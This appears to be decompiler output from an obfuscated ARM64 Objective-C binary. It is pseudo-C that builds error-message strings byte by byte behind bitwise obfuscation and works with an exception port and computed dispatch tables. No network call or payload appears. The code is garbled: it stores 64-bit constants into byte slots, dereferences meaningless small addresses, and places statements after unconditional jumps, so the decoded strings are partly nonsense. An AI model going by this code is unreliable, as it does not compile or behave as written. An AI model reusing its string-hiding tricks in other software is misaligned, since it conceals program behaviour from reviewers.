    *(uint64_t *)(frame + 0x400) = 0x101fa4b00;  /* 0x1013bf968 */
    *(uint64_t *)(frame + 0x3f0) = 0x101fa2ae0;  /* 0x1013bf96c */
    *(uint64_t *)(frame + 0x3ec) = 0x94;  /* 0x1013bf97c */
    *(uint64_t *)(frame + 0x3e0) = 0x101fa4b10;  /* 0x1013bf980 */
    *(uint64_t *)(frame + 0x3d0) = 0x101fa2ae0;  /* 0x1013bf984 */
    *(uint64_t *)(frame + 0x3cc) = 0x74;  /* 0x1013bf994 */
    *(uint64_t *)(frame + 0x3c0) = 0x101fa4b20;  /* 0x1013bf998 */
    *(uint64_t *)(frame + 0x3b0) = 0x101fa4b30;  /* 0x1013bf9ac */
    *(uint64_t *)(frame + 0x3a0) = 0x101fa4b40;  /* 0x1013bf9b0 */
    *(uint64_t *)(frame + 0x390) = 0x101fa4b50;  /* 0x1013bf9c4 */
    *(uint64_t *)(frame + 0x380) = 0x101fa4b60;  /* 0x1013bf9c8 */
    *(uint64_t *)(frame + 0x370) = 0x101fa4b70;  /* 0x1013bf9d4 */
    *(uint64_t *)(frame + 0x360) = 0x101fa2ae0;  /* 0x1013bf9d8 */
    *(uint64_t *)(frame + 0x35c) = 0x93;  /* 0x1013bf9e0 */
    *(uint64_t *)(frame + 0x350) = 0x101fa4b80;  /* 0x1013bf9f4 */
    *(uint64_t *)(frame + 0x340) = 0x101fa4b90;  /* 0x1013bf9f8 */
    *(uint64_t *)(frame + 0x330) = 0x101fa4ba0;  /* 0x1013bfa04 */
    *(uint64_t *)(frame + 0x320) = 0x101fa2ae0;  /* 0x1013bfa08 */
    *(uint64_t *)(frame + 0x31c) = 0x82;  /* 0x1013bfa10 */
    *(uint64_t *)(frame + 0x310) = 0x101fa2ae0;  /* 0x1013bfa14 */
    *(uint64_t *)(frame + 0x30c) = 0x93;  /* 0x1013bfa18 */
    *(uint64_t *)(frame + 0x300) = 0x101fa4bb0;  /* 0x1013bfa24 */
    *(uint64_t *)(frame + 0x2f0) = 0x101fa2ae0;  /* 0x1013bfa28 */
    *(uint64_t *)(frame + 0x2ec) = 0x83;  /* 0x1013bfa30 */
    *(uint64_t *)(frame + 0x2e0) = 0x101fa2ae0;  /* 0x1013bfa34 */
    *(uint64_t *)(frame + 0x2dc) = 0x83;  /* 0x1013bfa38 */
    *(uint64_t *)(frame + 0x2d0) = 0x101fa2ae0;  /* 0x1013bfa3c */
    *(uint64_t *)(frame + 0x2cc) = 0x93;  /* 0x1013bfa40 */
    *(uint64_t *)(frame + 0x2c0) = 0x101fa4bc0;  /* 0x1013bfa4c */
    *(uint64_t *)(frame + 0x2b0) = 0x101fa2ae0;  /* 0x1013bfa50 */
    *(uint64_t *)(frame + 0x2ac) = 0x86;  /* 0x1013bfa58 */
    *(uint64_t *)(frame + 0x2a0) = 0x101fa4bd0;  /* 0x1013bfa6c */
    *(uint64_t *)(frame + 0x290) = 0x101fa4be0;  /* 0x1013bfa70 */
    *(uint64_t *)(frame + 0x280) = 0x101fa4bf0;  /* 0x1013bfa84 */
    *(uint64_t *)(frame + 0x270) = 0x101fa4c00;  /* 0x1013bfa88 */
    *(uint64_t *)(frame + 0x260) = 0x101fa4c10;  /* 0x1013bfa9c */
    *(uint64_t *)(frame + 0x250) = 0x101fa4c20;  /* 0x1013bfaa0 */
    *(uint64_t *)(frame + 0x240) = 0x101fa2ae0;  /* 0x1013bfaa4 */
    *(uint64_t *)(frame + 0x23c) = 0x91;  /* 0x1013bfaac */
    *(uint64_t *)(frame + 0x230) = 0x101fa2ae0;  /* 0x1013bfab0 */
    *(uint64_t *)(frame + 0x22c) = 0x93;  /* 0x1013bfab4 */
    *(uint64_t *)(frame + 0x220) = 0x101fa4c30;  /* 0x1013bfac0 */
    *(uint64_t *)(frame + 0x210) = 0x101fa4c40;  /* 0x1013bfacc */
    *(uint64_t *)(frame + 0x200) = 0x101fa2ae0;  /* 0x1013bfad0 */
    *(uint64_t *)(frame + 0x1fc) = 0x93;  /* 0x1013bfad4 */
    *(uint64_t *)(frame + 0x1f0) = 0x101fa2ae0;  /* 0x1013bfad8 */
    *(uint64_t *)(frame + 0x1ec) = 0x93;  /* 0x1013bfadc */
    *(uint64_t *)(frame + 0x1e0) = 0x101fa2ae0;  /* 0x1013bfae0 */
    *(uint64_t *)(frame + 0x1dc) = 0x93;  /* 0x1013bfae4 */
    *(uint64_t *)(frame + 0x1d0) = 0x101fa2ae0;  /* 0x1013bfae8 */
    *(uint64_t *)(frame + 0x1cc) = 0x94;  /* 0x1013bfaec */
    *(uint64_t *)(frame + 0x1c0) = 0x101fa2ae0;  /* 0x1013bfaf0 */
    *(uint64_t *)(frame + 0x1bc) = 0x95;  /* 0x1013bfaf8 */
    if (((*(uint32_t *)(0x102083f04)) == 0x0 ) goto L_1013bfb04;  /* 0x1013bfb00 */
    goto L_1013c0a54;  /* 0x1013bfb00 */
    *(uint8_t *)(0x101fa00c0) = 0x50;  /* 0x1013bfb20 */
    *(uint8_t *)(0x101fa00c0 + 0x1) = 0x77;  /* 0x1013bfb38 */
    *(uint8_t *)(0x101fa00c0 + 0x2) = 0x6f;  /* 0x1013bfb44 */
    *(uint8_t *)(0x101fa00c0 + 0x3) = 0x63;  /* 0x1013bfb54 */
    *(uint8_t *)(0x101fa00c0 + 0x4) = 0x65;  /* 0x1013bfb64 */
    *(uint8_t *)(0x101fa00c0 + 0x5) = 0x73;  /* 0x1013bfb74 */
    *(uint8_t *)(0x101fa00c0 + 0x6) = 0x7b;  /* 0x1013bfb88 */
    *(uint8_t *)(0x101fa00c0 + 0x7) = 0x8a;  /* 0x1013bfba0 */
    *(uint8_t *)(0x101fa00c0 + 0x8) = 0x6d;  /* 0x1013bfbb0 */
    *(uint8_t *)(0x101fa00c0 + 0x9) = 0x69;  /* 0x1013bfbc0 */
    *(uint8_t *)(0x101fa00c0 + 0xa) = 0x67;  /* 0x1013bfbd0 */
    *(uint8_t *)(0x101fa00c0 + 0xb) = 0xffffffffffffffff;  /* 0x1013bfbe4 */
    *(uint8_t *)(0x101fa00c0 + 0xc) = 0x74;  /* 0x1013bfbfc */
    *(uint8_t *)(0x101fa00c0 + 0xd) = 0x20;  /* 0x1013bfc0c */
    *(uint8_t *)(0x101fa00c0 + 0xe) = (0xa1 & ~ 0xc9) | 0x48;  /* 0x1013bfc28 */
    *(uint8_t *)(0x101fa00c0 + 0xf) = (0x98 & ~ 0xf9) | 0x61;  /* 0x1013bfc44 */
    *(uint8_t *)(0x101fa00c0 + 0x10) = 0x76;  /* 0x1013bfc54 */
    *(uint8_t *)(0x101fa00c0 + 0x11) = 0x65;  /* 0x1013bfc64 */
    *(uint8_t *)(0x101fa00c0 + 0x12) = 0x20;  /* 0x1013bfc74 */
    *(uint8_t *)(0x101fa00c0 + 0x13) = 0x63;  /* 0x1013bfc84 */
    *(uint8_t *)(0x101fa00c0 + 0x14) = 0xaaaaaa72;  /* 0x1013bfc90 */
    *(uint8_t *)(0x101fa00c0 + 0x15) = 0x7b;  /* 0x1013bfca8 */
    *(uint8_t *)(0x101fa00c0 + 0x16) = (0x6f & ~ 0x51) | 0x10 ^ 0x4d;  /* 0x1013bfccc */
    *(uint8_t *)(0x101fa00c0 + 0x17) = 0x68;  /* 0x1013bfcdc */
    *(uint8_t *)(0x101fa00c0 + 0x18) = (0x96 & ~ 0xce) | 0x48 ^ 0x3d;  /* 0x1013bfd04 */
    *(uint8_t *)(0x101fa00c0 + 0x19) = 0x64;  /* 0x1013bfd10 */
    *(uint8_t *)(0x101fa00c0 + 0x1a) = 0x21;  /* 0x1013bfd20 */
    *(uint8_t *)(0x101fa00c0 + 0x1b) = (0xec & ~ 0xcc) | 0x0;  /* 0x1013bfd3c */
    *(uint8_t *)(0x101fa00c0 + 0x1c) = 0x6b;  /* 0x1013bfd58 */
    *(uint8_t *)(0x101fa00c0 + 0x1d) = 0xaaaaaa6e;  /* 0x1013bfd64 */
    *(uint8_t *)(0x101fa00c0 + 0x1e) = 0x65;  /* 0x1013bfd70 */
    *(uint8_t *)(0x101fa00c0 + 0x1f) = 0x78;  /* 0x1013bfd7c */
    *(uint8_t *)(0x101fa00c0 + 0x20) = 0x70;  /* 0x1013bfd88 */
    *(uint8_t *)(0x101fa00c0 + 0x21) = 0x6f;  /* 0x1013bfda0 */
    *(uint8_t *)(0x101fa00c0 + 0x22) = 0x90;  /* 0x1013bfdb8 */
    *(uint8_t *)(0x101fa00c0 + 0x23) = 0x74;  /* 0x1013bfdc8 */
    *(uint8_t *)(0x101fa00c0 + 0x24) = 0x65;  /* 0x1013bfdd8 */
    *(uint8_t *)(0x101fa00c0 + 0x25) = 0x74;  /* 0x1013bfdf0 */
    *(uint8_t *)(0x101fa00c0 + 0x26) = (0xb2 & ~ 0x92) | 0x0;  /* 0x1013bfe08 */
    *(uint8_t *)(0x101fa00c0 + 0x27) = (0x65 & ~ 0x11) | 0x10;  /* 0x1013bfe24 */
    *(uint8_t *)(0x101fa00c0 + 0x28) = (0xf5 & ~ 0x87) | 0x2;  /* 0x1013bfe40 */
    *(uint64_t *)(frame + 0x190) = functionPointer;  /* 0x1013bfe50 */
    *(uint8_t *)(0x101fa00c0 + 0x29) = 0xbe & (0x57 | ~ 0x36);  /* 0x1013bfe64 */
    *(uint8_t *)(0x101fa00c0 + 0x2a) = 0x70;  /* 0x1013bfe70 */
    *(uint8_t *)(0x101fa00c0 + 0x2b) = 0x20;  /* 0x1013bfe7c */
    *(uint8_t *)(0x101fa00c0 + 0x2c) = 0x77;  /* 0x1013bfe90 */
    *(uint8_t *)(0x101fa00c0 + 0x2d) = 0x90;  /* 0x1013bfea8 */
    *(uint8_t *)(0x101fa00c0 + 0x2e) = 0x3d;  /* 0x1013bfeb4 */
    *(uint8_t *)(0x101fa00c0 + 0x2f) = (0xa2 & ~ 0x92) | 0x10;  /* 0x1013bfed0 */
    *(uint8_t *)(0x101fa00c0 + 0x30) = (0x15 & ~ 0x6d) | 0x68;  /* 0x1013bfeec */
    *(uint8_t *)(0x101fa00c0 + 0x31) = (0x59 & ~ 0x7c) | 0x24;  /* 0x1013bff00 */
    *(uint8_t *)(0x101fa00c0 + 0x32) = 0xfffffffffffffffd;  /* 0x1013bff14 */
    *(uint8_t *)(0x101fa00c0 + 0x33) = 0x82 | (0x75 & ~ 0xe6);  /* 0x1013bff34 */
    *(uint8_t *)(0x101fa00c0 + 0x34) = 0x78;  /* 0x1013bff44 */
    *(uint8_t *)(0x101fa00c0 + 0x35) = 0x61;  /* 0x1013bff58 */
    *(uint8_t *)(0x101fa00c0 + 0x36) = 0x6c;  /* 0x1013bff64 */
    *(uint8_t *)(0x101fa00c0 + 0x37) = 0x72;  /* 0x1013bff74 */
    *(uint8_t *)(0x101fa00c0 + 0x38) = 0x3d;  /* 0x1013bff84 */
    *(uint8_t *)(0x101fa00c0 + 0x39) = 0xef & (0x91 | ~ 0xa1);  /* 0x1013bff9c */
    *(uint8_t *)(0x101fa00c0 + 0x3a) = 0x7a;  /* 0x1013bffb0 */
    *(uint8_t *)(0x101fa00c0 + 0x3b) = 0xc8 | (0x37 & ~ 0xed);  /* 0x1013bffcc */
    *(uint8_t *)(0x101fa00c0 + 0x3c) = 0xd3 & (0x2f | ~ 0x43);  /* 0x1013bffec */
    *(uint8_t *)(0x101fa00c0 + 0x3d) = 0x6c;  /* 0x1013bfff8 */
    *(uint8_t *)(0x101fa00c0 + 0x3e) = 0x78;  /* 0x1013c0008 */
    *(uint8_t *)(0x101fa00c0 + 0x3f) = 0x0;  /* 0x1013c0014 */
    *(uint8_t *)(0x101fa0075) = 0x72;  /* 0x1013c0030 */
    *(uint8_t *)(0x101fa0075 + 0x1) = 0x65;  /* 0x1013c003c */
    *(uint8_t *)(0x101fa0075 + 0x2) = (0x95 & ~ 0xe1) | 0x60;  /* 0x1013c0054 */
    *(uint8_t *)(0x101fa0075 + 0x3) = 0xf9 & (0xa6 | ~ 0xf9);  /* 0x1013c006c */
    *(uint8_t *)(0x101fa0075 + 0x4) = 0xe6;  /* 0x1013c0088 */
    *(uint8_t *)(0x101fa0075 + 0x5) = 0x888888de;  /* 0x1013c00a4 */
    *(uint8_t *)(0x101fa0075 + 0x6) = (0x92 & ~ 0xf6) | 0x64;  /* 0x1013c00c0 */
    *(uint8_t *)(0x101fa0075 + 0x7) = 0x7f;  /* 0x1013c00d8 */
    *(uint8_t *)(0x101fa0075 + 0x8) = (0x12 & ~ 0x77) | 0x65;  /* 0x1013c00f4 */
    *(uint8_t *)(0x101fa0075 + 0x9) = (0xbe & ~ 0x6c) | 0x40 ^ 0xa6;  /* 0x1013c0114 */
    *(uint8_t *)(0x101fa0075 + 0xa) = 0x0;  /* 0x1013c0124 */
    *(uint8_t *)(0x101fa0040) = (0x34 | ~ 0x99) & 0xdb;  /* 0x1013c014c */
    *(uint8_t *)(0x101fa0040 + 0x1) = 0x67;  /* 0x1013c0160 */
    *(uint8_t *)(0x101fa0040 + 0x2) = 0x6d;  /* 0x1013c016c */
    *(uint8_t *)(0x101fa0040 + 0x3) = (0x9c & ~ 0xf3) | 0x63;  /* 0x1013c0188 */
    *(uint8_t *)(0x101fa0040 + 0x4) = 0x74;  /* 0x1013c0198 */
    *(uint8_t *)(0x101fa0040 + 0x5) = (0x5b | ~ 0xc1) & 0xe5;  /* 0x1013c01b4 */
    *(uint8_t *)(0x101fa0040 + 0x6) = 0x20;  /* 0x1013c01c0 */
    *(uint8_t *)(0x101fa0040 + 0x7) = 0x63;  /* 0x1013c01d0 */
    *(uint8_t *)(0x101fa0040 + 0x8) = 0x69;  /* 0x1013c01e4 */
    *(uint8_t *)(0x101fa0040 + 0x9) = 0x6c;  /* 0x1013c01f0 */
    *(uint8_t *)(0x101fa0040 + 0xa) = 0x6e;  /* 0x1013c0208 */
    *(uint8_t *)(0x101fa0040 + 0xb) = 0xffffff20;  /* 0x1013c0214 */
    *(uint8_t *)(0x101fa0040 + 0xc) = 0xfb & (0x95 | ~ 0xf3);  /* 0x1013c022c */
    *(uint8_t *)(0x101fa0040 + 0xd) = 0x61;  /* 0x1013c0238 */
    *(uint8_t *)(0x101fa0040 + 0xe) = 0xffffff75;  /* 0x1013c0244 */
    *(uint8_t *)(0x101fa0040 + 0xf) = 0xaf;  /* 0x1013c025c */
    *(uint8_t *)(0x101fa0040 + 0x10) = 0xb7;  /* 0x1013c027c */
    *(uint8_t *)(0x101fa0040 + 0x11) = 0x65;  /* 0x1013c0288 */
    *(uint8_t *)(0x101fa0040 + 0x12) = (0xd1 & ~ 0xb5) | 0x24;  /* 0x1013c02a0 */
    *(uint8_t *)(0x101fa0040 + 0x13) = 0x20;  /* 0x1013c02b0 */
    *(uint8_t *)(0x101fa0040 + 0x14) = 0x61;  /* 0x1013c02c4 */
    *(uint8_t *)(0x101fa0040 + 0x15) = 0x75;  /* 0x1013c02d8 */
    *(uint8_t *)(0x101fa0040 + 0x16) = 0x20;  /* 0x1013c02e8 */
    *(uint8_t *)(0x101fa0040 + 0x17) = 0x25;  /* 0x1013c02f8 */
    *(uint8_t *)(0x101fa0040 + 0x18) = (0x47 & ~ 0xd0) | 0x90 ^ 0xe4;  /* 0x1013c031c */
    *(uint8_t *)(0x101fa0040 + 0x19) = (0xea & ~ 0xca) | 0x0;  /* 0x1013c0330 */
    *(uint8_t *)(0x101fa0040 + 0x1a) = 0x65;  /* 0x1013c033c */
    *(uint8_t *)(0x101fa0040 + 0x1b) = 0x6e;  /* 0x1013c0348 */
    *(uint8_t *)(0x101fa0040 + 0x1c) = 0x74;  /* 0x1013c0358 */
    *(uint8_t *)(0x101fa0040 + 0x1d) = 0x9 | (0x84 & ~ 0x9);  /* 0x1013c0378 */
    *(uint8_t *)(0x101fa0040 + 0x1e) = (0xd8 & ~ 0xef) | 0x27 ^ 0x4e;  /* 0x1013c039c */
    *(uint8_t *)(0x101fa0040 + 0x1f) = 0x20;  /* 0x1013c03a8 */
    *(uint8_t *)(0x101fa0040 + 0x20) = (0x6c & ~ 0xd4) | 0x90 ^ 0xc8;  /* 0x1013c03c4 */
    *(uint8_t *)(0x101fa0040 + 0x21) = (0xa & ~ 0x69) | 0x61;  /* 0x1013c03d8 */
    *(uint8_t *)(0x101fa0040 + 0x22) = 0x3d;  /* 0x1013c03e8 */
    *(uint8_t *)(0x101fa0040 + 0x23) = 0xaaaaaa30;  /* 0x1013c03f4 */
    *(uint8_t *)(0x101fa0040 + 0x24) = (0x2c & ~ 0x54) | 0x50;  /* 0x1013c0410 */
    *(uint8_t *)(0x101fa0040 + 0x25) = 0x22222225;  /* 0x1013c041c */
    *(uint8_t *)(0x101fa0040 + 0x26) = 0x7f;  /* 0x1013c0434 */
    *(uint8_t *)(0x101fa0040 + 0x27) = 0x5555556c;  /* 0x1013c0440 */
    *(uint8_t *)(0x101fa0040 + 0x28) = (0x85 & ~ 0xfd) | 0x78;  /* 0x1013c045c */
    *(uint8_t *)(0x101fa0040 + 0x29) = (0xb1 & ~ 0xc7) | 0x46 ^ 0x76;  /* 0x1013c047c */
    *(uint8_t *)(0x101f9fff0) = 0xffffff52;  /* 0x1013c0498 */
    *(uint8_t *)(0x101f9fff0 + 0x1) = (0xca & ~ 0xbc) | 0x34 ^ 0x13;  /* 0x1013c04b8 */
    *(uint8_t *)(0x101f9fff0 + 0x2) = (0x59 & ~ 0x34) | 0x24;  /* 0x1013c04cc */
    *(uint8_t *)(0x101f9fff0 + 0x3) = 0x6f;  /* 0x1013c04d8 */
    *(uint8_t *)(0x101f9fff0 + 0x4) = 0x75;  /* 0x1013c04ec */
    *(uint8_t *)(0x101f9fff0 + 0x5) = 0x65;  /* 0x1013c04f8 */
    *(uint8_t *)(0x101f9fff0 + 0x6) = 0x20;  /* 0x1013c0504 */
    *(uint8_t *)(0x101f9fff0 + 0x7) = (0x30 & ~ 0x53) | 0x43;  /* 0x1013c051c */
    *(uint8_t *)(0x101f9fff0 + 0x8) = (0x20 & ~ 0xf4) | 0xd4 ^ 0xb5;  /* 0x1013c053c */
    *(uint8_t *)(0x101f9fff0 + 0x9) = (0x31 & ~ 0x7c) | 0x4c ^ 0x21;  /* 0x1013c055c */
    *(uint8_t *)(0x101f9fff0 + 0xa) = 0x7e;  /* 0x1013c0574 */
    *(uint8_t *)(0x101f9fff0 + 0xb) = (0xb5 | ~ 0x6a) & 0x6a;  /* 0x1013c058c */
    *(uint8_t *)(0x101f9fff0 + 0xc) = 0x8b | (0x50 & ~ 0xdb);  /* 0x1013c05ac */
    *(uint8_t *)(0x101f9fff0 + 0xd) = 0x6b;  /* 0x1013c05c4 */
    *(uint8_t *)(0x101f9fff0 + 0xe) = 0x6d;  /* 0x1013c05d0 */
    *(uint8_t *)(0x101f9fff0 + 0xf) = 0x67;  /* 0x1013c05e4 */
    *(uint8_t *)(0x101f9fff0 + 0x10) = 0xffffffffffffffee;  /* 0x1013c05f8 */
    *(uint8_t *)(0x101f9fff0 + 0x11) = 0xffffff20;  /* 0x1013c0604 */
    *(uint8_t *)(0x101f9fff0 + 0x12) = (0x56 & ~ 0x39) | 0x29;  /* 0x1013c0620 */
    *(uint8_t *)(0x101f9fff0 + 0x13) = 0x75;  /* 0x1013c062c */
    *(uint8_t *)(0x101f9fff0 + 0x14) = 0x74;  /* 0x1013c063c */
    *(uint8_t *)(0x101f9fff0 + 0x15) = 0x94 | (0x4b & ~ 0x94);  /* 0x1013c065c */
    /* 0x1013c0668: bfxil w13, w11, #0, #5 */
    *(uint8_t *)(0x101f9fff0 + 0x16) = 0x81;  /* 0x1013c066c */
    *(uint8_t *)(0x101f9fff0 + 0x17) = 0x66;  /* 0x1013c067c */
    *(uint8_t *)(0x101f9fff0 + 0x18) = 0x74;  /* 0x1013c0688 */
    *(uint8_t *)(0x101f9fff0 + 0x19) = 0x65;  /* 0x1013c0698 */
    *(uint8_t *)(0x101f9fff0 + 0x1a) = 0x72;  /* 0x1013c06a8 */
    *(uint8_t *)(0x101f9fff0 + 0x1b) = 0xffffffffffffffe7;  /* 0x1013c06bc */
    *(uint8_t *)(0x101f9fff0 + 0x1c) = 0x25;  /* 0x1013c06d4 */
    *(uint8_t *)(0x101f9fff0 + 0x1d) = 0x73;  /* 0x1013c06e4 */
    *(uint8_t *)(0x101f9fff0 + 0x1e) = (0x75 | ~ 0x8a) & 0x8a;  /* 0x1013c06fc */
    *(uint8_t *)(0x101f9ffb0) = 0x52;  /* 0x1013c0718 */
    *(uint8_t *)(0x101f9ffb0 + 0x1) = 0x65;  /* 0x1013c0728 */
    *(uint8_t *)(0x101f9ffb0 + 0x2) = 0x6d;  /* 0x1013c0734 */
    *(uint8_t *)(0x101f9ffb0 + 0x3) = (0x21 & ~ 0x4e) | 0x4e;  /* 0x1013c074c */
    *(uint8_t *)(0x101f9ffb0 + 0x4) = 0x74;  /* 0x1013c075c */
    *(uint8_t *)(0x101f9ffb0 + 0x5) = 0x65;  /* 0x1013c076c */
    *(uint8_t *)(0x101f9ffb0 + 0x6) = 0xffffff20;  /* 0x1013c0778 */
    *(uint8_t *)(0x101f9ffb0 + 0x7) = 0xdc;  /* 0x1013c0790 */
    *(uint8_t *)(0x101f9ffb0 + 0x8) = 0x61;  /* 0x1013c079c */
    *(uint8_t *)(0x101f9ffb0 + 0x9) = 0x6c;  /* 0x1013c07a8 */
    *(uint8_t *)(0x101f9ffb0 + 0xa) = 0x9b & (0xe6 | ~ 0x8a);  /* 0x1013c07c8 */
    *(uint8_t *)(0x101f9ffb0 + 0xb) = (0x6a & ~ 0x4a) | 0x0;  /* 0x1013c07dc */
    *(uint8_t *)(0x101f9ffb0 + 0xc) = 0x74;  /* 0x1013c07ec */
    *(uint8_t *)(0x101f9ffb0 + 0xd) = 0x3c;  /* 0x1013c0808 */
    *(uint8_t *)(0x101f9ffb0 + 0xe) = 0xf4;  /* 0x1013c0820 */
    *(uint8_t *)(0x101f9ffb0 + 0xf) = 0x7f;  /* 0x1013c0838 */
    *(uint8_t *)(0x101f9ffb0 + 0x10) = 0x64;  /* 0x1013c0848 */
    *(uint8_t *)(0x101f9ffb0 + 0x11) = (0x42 & ~ 0x62) | 0x20;  /* 0x1013c0864 */
    *(uint8_t *)(0x101f9ffb0 + 0x12) = (0x58 & ~ 0x38) | 0x20 ^ 0xf;  /* 0x1013c0884 */
    *(uint8_t *)(0x101f9ffb0 + 0x13) = (0x54 & ~ 0xaa) | 0xaa ^ 0x8b;  /* 0x1013c08a4 */
    *(uint8_t *)(0x101f9ffb0 + 0x14) = (0x93 & ~ 0xe7) | 0x64;  /* 0x1013c08b8 */
    *(uint8_t *)(0x101f9ffb0 + 0x15) = 0x20;  /* 0x1013c08c8 */
    *(uint8_t *)(0x101f9ffb0 + 0x16) = 0x62;  /* 0x1013c08d4 */
    *(uint8_t *)(0x101f9ffb0 + 0x17) = 0xffffff65;  /* 0x1013c08e0 */
    *(uint8_t *)(0x101f9ffb0 + 0x18) = 0x66;  /* 0x1013c08f0 */
    *(uint8_t *)(0x101f9ffb0 + 0x19) = (0x41 & ~ 0x2e) | 0x2e;  /* 0x1013c0908 */
    *(uint8_t *)(0x101f9ffb0 + 0x1a) = (0x69 & ~ 0x79) | 0x10 ^ 0x62;  /* 0x1013c0928 */
    *(uint8_t *)(0x101f9ffb0 + 0x1b) = 0x21;  /* 0x1013c0940 */
    *(uint8_t *)(0x101f9ffb0 + 0x1c) = (0x8c & ~ 0xac) | 0x20;  /* 0x1013c095c */
    *(uint8_t *)(0x101f9ffb0 + 0x1d) = 0x25;  /* 0x1013c096c */
    *(uint8_t *)(0x101f9ffb0 + 0x1e) = 0x4 | (0x8a & ~ 0x6);  /* 0x1013c0984 */
    *(uint8_t *)(0x101f9ffb0 + 0x1f) = 0x0;  /* 0x1013c0990 */
    *(uint8_t *)(0x101f9ff7a) = 0x28;  /* 0x1013c09ac */
    *(uint8_t *)(0x101f9ff7a + 0x1) = 0x75;  /* 0x1013c09c0 */
    *(uint8_t *)(0x101f9ff7a + 0x2) = (0x19 & ~ 0x77) | 0x66;  /* 0x1013c09d4 */
    *(uint8_t *)(0x101f9ff7a + 0x3) = 0x7b;  /* 0x1013c09e8 */
    *(uint8_t *)(0x101f9ff7a + 0x4) = 0x6e;  /* 0x1013c09fc */
    *(uint8_t *)(0x101f9ff7a + 0x5) = 0x6f;  /* 0x1013c0a08 */
    *(uint8_t *)(0x101f9ff7a + 0x6) = 0x7f;  /* 0x1013c0a1c */
    *(uint8_t *)(0x101f9ff7a + 0x7) = 0xffffff6e;  /* 0x1013c0a28 */
    *(uint8_t *)(0x101f9ff7a + 0x8) = (0x2 & ~ 0x2b) | 0x29;  /* 0x1013c0a40 */
    *(uint8_t *)(0x101f9ff7a + 0x9) = 0x0;  /* 0x1013c0a50 */
    *(uint64_t *)(0x102083f04) = 0x1;  /* 0x1013c0a58 */
    *(uint64_t *)(frame + 0x1a8) = frame + 0x0;  /* 0x1013c0a60 */
    *(uint64_t *)(frame + 0x44c) = *(uint8_t *)(0x41 + 0x13);  /* 0x1013c0a7c */
    goto *(dispatch_101fa4ab0[*(uint8_t *)(0x41 + 0x13)]);  /* table 101fa4ab0, 64 entries; first: 0x1013c0aac, 0x1013c0a90, 0x1013c0aa8, 0x1013c0aac, 0x1013c0afc, 0x1013c0bb4 ... */  /* 0x1013c0a8c */
    *(uint64_t *)(frame + 0x43c) = *(uint8_t *)(0x41 + 0x12);  /* 0x1013c0a94 */
    goto *(dispatch_101fa4ac0[*(uint8_t *)(0x41 + 0x12)]);  /* table 101fa4ac0, 64 entries; first: 0x1013c0aa8, 0x1013c0aac, 0x1013c0afc, 0x1013c0bb4, 0x1013c0b7c, 0x1013c0c78 ... */  /* 0x1013c0aa4 */
    goto L_1013c11c4;  /* 0x1013c0aa8 */
L_1013c0aac:;
    uint64_t t_ac0 = sub_1013bbf58(functionPointer, 0x95, 0x62, exceptionPort, 0x8b, 0x8a);  /* 0x1013c0ac0 */
    *(uint64_t *)(frame + 0x190) = (pL6rY9nF4k > 0x2710 ? pL6rY9nF4k : 0x2710);  /* 0x1013c0ad8 */
    uint64_t t_ae4 = sub_10100cb50(exceptionPort, frame + 0x0, (pL6rY9nF4k > 0x2710 ? pL6rY9nF4k : 0x2710), 0x0, 0x8b, 0x8a);  /* 0x1013c0ae4 */
    *(uint64_t *)(frame + 0x42c) = t_ae4;  /* 0x1013c0ae8 */
    goto *(dispatch_101fa4ad0[t_ae4]);  /* table 101fa4ad0, 64 entries; first: 0x1013c0afc, 0x1013c0bb4, 0x1013c0b7c, 0x1013c0c78, 0x1013c0c78, 0x1013c0b98 ... */  /* 0x1013c0af8 */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x110 + -0x10) = (functionName == 0x0 ? 0x101f9ff7a : functionName);  /* 0x1013c0b28 */
    [0x4008000000000214 stringWithFormat:0x101fa0100];  /* 0x1013c0b34 */
    uint64_t t_b3c = (uint64_t)_objc_retainAutoreleasedReturnValue(0);  /* 0x1013c0b3c */
    id r_b58 = [0x41 setLastError:t_b3c];  /* 0x1013c0b58 */
    _objc_release(t_b3c);  /* 0x1013c0b60 */
    *(uint64_t *)(frame + 0x41c) = ((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0);  /* 0x1013c0b68 */
    if (((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ) goto L_1013c0c78;  /* 0x1013c0b78 */
    goto L_1013c0b7c;  /* 0x1013c0b78 */
    *(uint64_t *)(frame + 0x40c) = *(uint8_t *)(0x41 + 0x10);  /* 0x1013c0b84 */
    goto *(dispatch_101fa4af0[*(uint8_t *)(0x41 + 0x10)]);  /* table 101fa4af0, 64 entries; first: 0x1013c0c78, 0x1013c0b98, 0x1013c112c, 0x1013c0c78, 0x1013c0be8, 0x1013c0c7c ... */  /* 0x1013c0b94 */
    *(uint64_t *)(frame + 0x3fc) = *(uint8_t *)(0x41 + 0x12);  /* 0x1013c0ba0 */
    goto *(dispatch_101fa4b00[*(uint8_t *)(0x41 + 0x12)]);  /* table 101fa4b00, 64 entries; first: 0x1013c112c, 0x1013c0c78, 0x1013c0be8, 0x1013c0c7c, 0x1013c0d14, 0x1013c0be8 ... */  /* 0x1013c0bb0 */
    *(uint64_t *)(frame + 0x190) = *(uint32_t *)(0x41 + 0x14);  /* 0x1013c0bb8 */
    *(uint64_t *)(frame + 0x198) = pL6rY9nF4k;  /* 0x1013c0bb8 */
    *(uint64_t *)(frame + 0x18c) = ((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0);  /* 0x1013c0bc0 */
    *(uint64_t *)(frame + 0x3dc) = (((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0) > 0x8 ? 1 : 0);  /* 0x1013c0bd0 */
    if ((((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0) > 0x8 ) goto L_1013c0c7c;  /* 0x1013c0be4 */
    goto L_1013c0be8;  /* 0x1013c0be4 */
    uint64_t t_c00 = (uint64_t)___memcpy_chk((*(uint64_t *)(frame + 0x1b8)) + 0x40, @selector(setLastError:), ((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0) << 0x3);  /* 0x1013c0c00 */
    uint64_t v1_c14 = ((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0) << 0x3 & 0x40 - ((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0) << 0x3 & 0xffffffffffffffbf;  /* 0x1013c0c14 */
    _bzero((*(uint64_t *)(frame + 0x1b8)) + 0x40 + ((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0), v1_c14);  /* 0x1013c0c18 */
